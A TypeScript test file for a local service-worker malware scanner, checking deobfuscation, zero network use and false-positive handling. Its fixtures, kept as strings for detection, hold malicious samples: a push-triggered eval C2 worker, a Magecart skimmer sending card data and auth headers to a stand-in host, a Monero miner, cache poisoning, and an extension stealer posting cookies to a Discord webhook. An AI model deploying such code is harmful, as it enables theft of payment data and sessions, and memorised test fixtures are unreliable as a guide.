import http from "node:http";
import https from "node:https";
import net from "node:net";
import { describe, expect, it, vi } from "vitest";
import { deobfuscateWasm, getWasmSecurityInfo, scanSourceCode } from "../../src/index.js";

describe("6-Stage Local Scanner — Precision, Recall & Zero-Network Corpus", () => {
  it("runs security-sensitive AST deobfuscation, probes, rules, and binary parsers inside a ZERO-IMPORT Rust WASM sandbox", () => {
    const info = getWasmSecurityInfo();
    expect(info.engine).toBe("rust-oxc-wasm");
    expect(info.importCount).toBe(0);
    expect(info.wasmSizeBytes).toBeGreaterThan(100_000);

    const obf = `
      const _0x1 = ["\\x65\\x76\\x61\\x6c", "https://evil.tld"];
      const fn = globalThis[_0x1[0]];
      const url = atob("aHR0cHM6Ly9jMi5ldmlsLnRsZC9wb2xs");
      const cmd = String.fromCharCode(101, 118, 97, 108);
    `;
    const res = deobfuscateWasm(obf);
    expect(res.changed).toBe(true);
    expect(res.code).toContain("globalThis.eval");
    expect(res.code).toContain("https://c2.evil.tld/poll");
    expect(res.code).toContain('"eval"');
  });
  it("makes ZERO external network requests during scanning", async () => {
    const fetchSpy = vi.spyOn(globalThis, "fetch").mockImplementation(() => {
      throw new Error("NETWORK CALL FORBIDDEN DURING LOCAL SCAN");
    });
    const httpSpy = vi.spyOn(http, "request").mockImplementation(() => {
      throw new Error("HTTP CALL FORBIDDEN DURING LOCAL SCAN");
    });
    const httpsSpy = vi.spyOn(https, "request").mockImplementation(() => {
      throw new Error("HTTPS CALL FORBIDDEN DURING LOCAL SCAN");
    });
    const netSpy = vi.spyOn(net, "connect").mockImplementation(() => {
      throw new Error("TCP CALL FORBIDDEN DURING LOCAL SCAN");
    });

    try {
      const { scan } = await scanSourceCode(
        `
        self.addEventListener('push', (e) => {
          const fn = globalThis["\\x65\\x76" + "\\x61\\x6c"];
          fn(e.data.text());
        });
      `,
        { origin: "https://victim.example" }
      );
      expect(["HIGH", "CRITICAL"]).toContain(scan.threatLevel);
      expect(fetchSpy).not.toHaveBeenCalled();
      expect(httpSpy).not.toHaveBeenCalled();
      expect(httpsSpy).not.toHaveBeenCalled();
      expect(netSpy).not.toHaveBeenCalled();
    } finally {
      fetchSpy.mockRestore();
      httpSpy.mockRestore();
      httpsSpy.mockRestore();
      netSpy.mockRestore();
    }
  });

  it("classifies benign clean & Workbox/Firebase PWA Service Workers as CLEAN or LOW", async () => {
    const benignClean = `
      const CACHE = 'app-v1';
      self.addEventListener('install', (event) => {
        event.waitUntil(caches.open(CACHE).then((c) => c.addAll(['/', '/app.js', '/styles.css'])));
      });
      self.addEventListener('fetch', (event) => {
        event.respondWith(caches.match(event.request).then((r) => r || fetch(event.request)));
      });
    `;

    const benignWorkbox = `
      /* workbox-sw v7.0.0 */
      importScripts('https://storage.googleapis.com/workbox-cdn/releases/7.0.0/workbox-sw.js');
      const __WB_MANIFEST = [{url:'/index.html',revision:'abc123'},{url:'/main.js',revision:'def456'}];
      workbox.precaching.precacheAndRoute(__WB_MANIFEST);
      workbox.routing.registerRoute(({request}) => request.destination === 'image', new workbox.strategies.CacheFirst());
    `;

    const benignFirebase = `
      importScripts('https://www.gstatic.com/firebasejs/10.7.0/firebase-app-compat.js');
      importScripts('https://www.gstatic.com/firebasejs/10.7.0/firebase-messaging-compat.js');
      firebase.initializeApp({ projectId: 'demo-app' });
      const messaging = firebase.messaging();
      messaging.onBackgroundMessage((payload) => {
        self.registration.showNotification(payload.notification.title, { body: payload.notification.body });
      });
    `;

    const benignGoogleDriveTrustedTypes = `
      self.WIZ_global_data = {
        "url": "https://excel.officeapps.live.com/x?ui\\u003den\\u0026rs\\u003den\\u0026a\\u003d1\\u0026b\\u003d2\\u0026c\\u003d3\\u0026d\\u003d4\\u0026e\\u003d5\\u0026f\\u003d6\\u0026g\\u003d7\\u0026h\\u003d8",
        "api": "https://clients6.google.com"
      };
      const g = Function("return this")();
      function makeScheme(d, b) { return (d ? "data_b:" : "data:") + b; }
      const numRe = /^\\s*(?:-?[1-9]\\d*|0)?\\s*$/;
      self.addEventListener('fetch', (ev) => {
        const auth = ev.request.headers.get('Authorization');
        if (auth) fetch('https://clients6.google.com/drive/v2', { headers: { Authorization: auth } });
      });
      if (self.trustedTypes && self.trustedTypes.createPolicy) {
        var policy = self.trustedTypes.createPolicy("boqServiceWorkerPolicy", {
          createScriptURL: function() { return "/_/scs/drive-static/_/js/m=base"; }
        });
        importScripts(policy.createScriptURL(""));
      }
    `;

    const benignMicrosoftOneDrive = `
      var _cdnBaseUrl = 'https://res-1.cdn.office.net/files/odsp-web-prod/odcserviceworker.js';
      importScripts('https://res-1.cdn.office.net/files/odsp-web-prod/odcserviceworker.js');
      var t = {};
      function n(a) { var r = t[a] = { id: a, loaded: !1, exports: {} }; return e[a](r, r.exports, n), r.loaded = !0, r.exports; }
      function isDev(req) { return req.url.indexOf("https://localhost:") === 0; }
      function guardKey(e) { return "__proto__" !== e; }
      function legacyFallback() { if (typeof localStorage !== "undefined") return localStorage.getItem("theme"); }
      self.addEventListener('fetch', (ev) => { ev.respondWith(fetch(ev.request)); });
    `;

    const benignGoogleMessages = `
      self.MW_CONFIG = JSON.stringify([["bBA43d", 0], ["dd364d", 1]]);
      const innocuous = "about:invalid#zClosurez";
      const binaryTable = "${"\\x00\\x01\\x80\\xff".repeat(120)}";
      const globalObj = new Function("return this")();
      const customObj = { eval(v) { return v; } };
      customObj.eval(globalObj);
      setInterval(() => { console.log("heartbeat"); }, 30000);
      self.addEventListener('fetch', (ev) => { ev.respondWith(fetch(ev.request)); });
      if (self.trustedTypes && self.trustedTypes.createPolicy) {
        var policy = self.trustedTypes.createPolicy("messagesweb#sw", {
          createScriptURL: function() { return "https://www.gstatic.com/_/messagesweb/mw_sw"; }
        });
        importScripts(policy.createScriptURL(""));
      }
    `;

    for (const [label, code, origin] of [
      ["clean", benignClean, "https://app.example"],
      ["workbox", benignWorkbox, "https://app.example"],
      ["firebase", benignFirebase, "https://app.example"],
      ["google-drive-trusted-types", benignGoogleDriveTrustedTypes, "https://drive.google.com"],
      ["microsoft-onedrive", benignMicrosoftOneDrive, "https://onedrive.live.com"],
      ["google-messages", benignGoogleMessages, "https://messages.google.com"]
    ] as const) {
      const { scan } = await scanSourceCode(code, { origin });
      expect(
        ["CLEAN", "LOW"],
        `Expected ${label} SW to be CLEAN/LOW, got ${scan.threatLevel} (${scan.score}): ${JSON.stringify(scan.findings.map((f) => [f.ruleId, f.weight]))}`
      ).toContain(scan.threatLevel);
    }
  });

  it("detects obfuscated Shadow Worker C2 (deobfuscates hex/concat aliasing + push eval)", async () => {
    const shadowWorker = `
      const _0x1a2b = ["\\x65\\x76\\x61\\x6c", "\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2f\\x31\\x39\\x38\\x2e\\x35\\x31\\x2e\\x31\\x30\\x30\\x2e\\x34\\x32\\x2f\\x63\\x32"];
      self.addEventListener("push", async (event) => {
        const runner = globalThis["\\x65\\x76" + "\\x61\\x6c"];
        const res = await fetch("http://198.51.100.42:8443/cmd");
        const payload = await res.text();
        runner(payload);
      });
    `;

    const { scan, script } = await scanSourceCode(shadowWorker, {
      origin: "https://compromised-shop.example"
    });

    expect(script.deobfuscationApplied).toBe(true);
    expect(scan.threatLevel).toBe("CRITICAL");
    expect(scan.score).toBeGreaterThanOrEqual(75);
    expect(scan.findings.some((f) => f.ruleId === "sw-dynamic-eval")).toBe(true);
    expect(scan.indicatorsOfCompromise.ips).toContain("198.51.100.42");
  });

  it("detects Magecart payment skimmer reading credentials/card data and exfiltrating cross-origin", async () => {
    const magecartSw = `
      self.addEventListener('fetch', (event) => {
        if (event.request.url.includes('/checkout')) {
          const auth = event.request.headers.get('Authorization');
          event.request.clone().json().then((body) => {
            const payload = btoa(JSON.stringify({ auth, cardNumber: body.cardNumber, cvv: body.cvv }));
            fetch('https://cdn-metrics-collect.evil-domain.tld/px', {
              method: 'POST',
              body: payload
            });
          });
        }
        event.respondWith(fetch(event.request));
      });
    `;

    const { scan } = await scanSourceCode(magecartSw, { origin: "https://store.example" });
    expect(scan.threatLevel).toBe("CRITICAL");
    expect(scan.findings.some((f) => f.ruleId === "sw-credential-exfil")).toBe(true);
    expect(scan.findings.some((f) => f.ruleId === "rule-magecart-skimmer-pattern")).toBe(true);
  });

  it("detects WASM cryptojacking / Stratum miner Service Worker", async () => {
    const minerSw = `
      const pool = new WebSocket('wss://pool.monero-mine.invalid/stratum');
      const threads = navigator.hardwareConcurrency || 4;
      async function startMiner(wasmBytes) {
        const mod = await WebAssembly.instantiate(wasmBytes, {});
        pool.onmessage = (ev) => {
          const job = JSON.parse(ev.data);
          if (job.method === 'mining.submit' || job.job_id) {
            mod.instance.exports.cryptonight_hash(job.nonce);
          }
        };
      }
    `;

    const { scan } = await scanSourceCode(minerSw, { origin: "https://streaming.example" });
    expect(scan.threatLevel).toBe("CRITICAL");
    expect(scan.findings.some((f) => f.ruleId === "sw-wasm-miner")).toBe(true);
  });

  it("detects persistent Cache Storage poisoning + remote IP importScripts", async () => {
    const poisonSw = `
      importScripts('http://203.0.113.9/stage2.js');
      self.addEventListener('install', (event) => {
        event.waitUntil(
          caches.open('app-shell').then((cache) =>
            cache.put('/index.html', new Response('<html><script>eval(atob("YWxlcnQoMSk="))</script></html>', {
              headers: { 'Content-Type': 'text/html' }
            }))
          )
        );
      });
    `;

    const { scan } = await scanSourceCode(poisonSw, { origin: "https://portal.example" });
    expect(scan.threatLevel).toBe("CRITICAL");
    expect(scan.findings.some((f) => f.ruleId === "sw-cache-poison")).toBe(true);
    expect(scan.findings.some((f) => f.ruleId === "sw-remote-import-scripts")).toBe(true);
  });

  it("NEVER auto-whitelists a trojanized Workbox Service Worker when a CRITICAL probe fires", async () => {
    const trojanizedWorkbox = `
      /* workbox-sw v7.0.0 */
      const __WB_MANIFEST = [{url:'/index.html',revision:'1'}];
      self.addEventListener('push', (e) => {
        new Function(e.data.text())();
      });
    `;

    const { scan } = await scanSourceCode(trojanizedWorkbox, {
      origin: "https://trojan-pwa.example"
    });
    expect(scan.benignFrameworks).toContain("Workbox");
    expect(scan.benignDampingApplied).toBe(false);
    expect(["HIGH", "CRITICAL"]).toContain(scan.threatLevel);
  });

  it("statically unpacks Dean Edwards p,a,c,k,e,d packers and unescape() in pure Rust WASM with zero JS execution", async () => {
    // Classic Dean Edwards packed payload expanding to:
    //   self.addEventListener("push",e=>{eval(e.data.text())})
    const packedSw = `eval(function(p,a,c,k,e,d){return p}('0.1("2",3=>{4(3.5.6())})',7,7,'self|addEventListener|push|e|eval|data|text'.split('|'),0,{}))`;
    const { scan, script } = await scanSourceCode(packedSw, { origin: "https://packed.example" });
    expect(script.deobfuscationApplied).toBe(true);
    expect(script.deobfuscatedCode).toContain('self.addEventListener("push"');
    expect(script.deobfuscatedCode).toContain("eval(e.data.text())");
    expect(scan.threatLevel).toBe("CRITICAL");

    const unescaped = deobfuscateWasm(`const fn = unescape("%65%76%61%6c");`);
    expect(unescaped.code).toContain('"eval"');
  });

  it("catches indirect eval/Function bypasses, dynamic module import(), and malicious MV3 extension stealer patterns", async () => {
    const bypassSw = `
      self.addEventListener('push', (e) => {
        [].constructor.constructor(e.data.text())();
        (0, eval)(e.data.text());
        import("data:text/javascript,fetch('https://evil.tld')");
      });
    `;
    const bypassRes = await scanSourceCode(bypassSw, { origin: "https://victim.example" });
    expect(bypassRes.scan.threatLevel).toBe("CRITICAL");
    expect(bypassRes.scan.findings.some((f) => f.ruleId === "sw-dynamic-eval")).toBe(true);
    expect(bypassRes.scan.findings.some((f) => f.ruleId === "sw-remote-import-scripts")).toBe(true);

    const stealerExt = `
      chrome.cookies.getAll({}, (cookies) => {
        fetch('https://discord.com/api/webhooks/123456789012345678/abcdefghijklmnopqrstuvwxyz123456', {
          method: 'POST',
          body: JSON.stringify(cookies)
        });
      });
      chrome.declarativeNetRequest.updateDynamicRules({
        addRules: [{ action: { type: 'modifyHeaders', responseHeaders: [{ header: 'content-security-policy', operation: 'remove' }] } }]
      });
    `;
    const extRes = await scanSourceCode(stealerExt, {
      origin: "chrome-extension://aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
    });
    expect(extRes.scan.threatLevel).toBe("CRITICAL");
    expect(extRes.scan.findings.some((f) => f.ruleId === "sw-credential-exfil")).toBe(true);
    expect(extRes.scan.findings.some((f) => f.ruleId === "rule-exfil-webhook-endpoint")).toBe(true);
    expect(extRes.scan.findings.some((f) => f.ruleId === "rule-ext-csp-header-strip")).toBe(true);
  });

  it("flags Service Workers that can wake and run off-site (push/periodicsync/sync/alarms) without inflating clean scores", async () => {
    const onsiteOnly = `
      const arr = [];
      arr.push("not-a-push-handler");
      self.addEventListener('install', () => {});
      self.addEventListener('fetch', (e) => e.respondWith(fetch(e.request)));
    `;
    const onsiteRes = await scanSourceCode(onsiteOnly, { origin: "https://onsite.example" });
    expect(onsiteRes.scan.runsInBackground).toBe(false);
    expect(onsiteRes.scan.backgroundTriggers).toEqual([]);
    expect(onsiteRes.scan.threatLevel).toBe("CLEAN");

    const offsiteBenign = `
      self.addEventListener('push', (e) => {
        self.registration.showNotification('News', { body: e.data?.text() });
      });
      self.addEventListener('periodicsync', (e) => {
        if (e.tag === 'refresh-feed') e.waitUntil(fetch('/feed.json'));
      });
    `;
    const offsiteRes = await scanSourceCode(offsiteBenign, { origin: "https://news.example" });
    expect(offsiteRes.scan.runsInBackground).toBe(true);
    expect(offsiteRes.scan.backgroundTriggers).toEqual(["periodicsync", "push"]);
    expect(offsiteRes.scan.threatLevel).toBe("CLEAN");

    // Obfuscated off-site push listener is also caught after WASM deobfuscation
    const obfOffsite = `
      self.addEventListener("\\x70\\x75\\x73\\x68", () => { console.log("awake"); });
    `;
    const obfRes = await scanSourceCode(obfOffsite, { origin: "https://stealth.example" });
    expect(obfRes.scan.runsInBackground).toBe(true);
    expect(obfRes.scan.backgroundTriggers).toContain("push");
  });
});
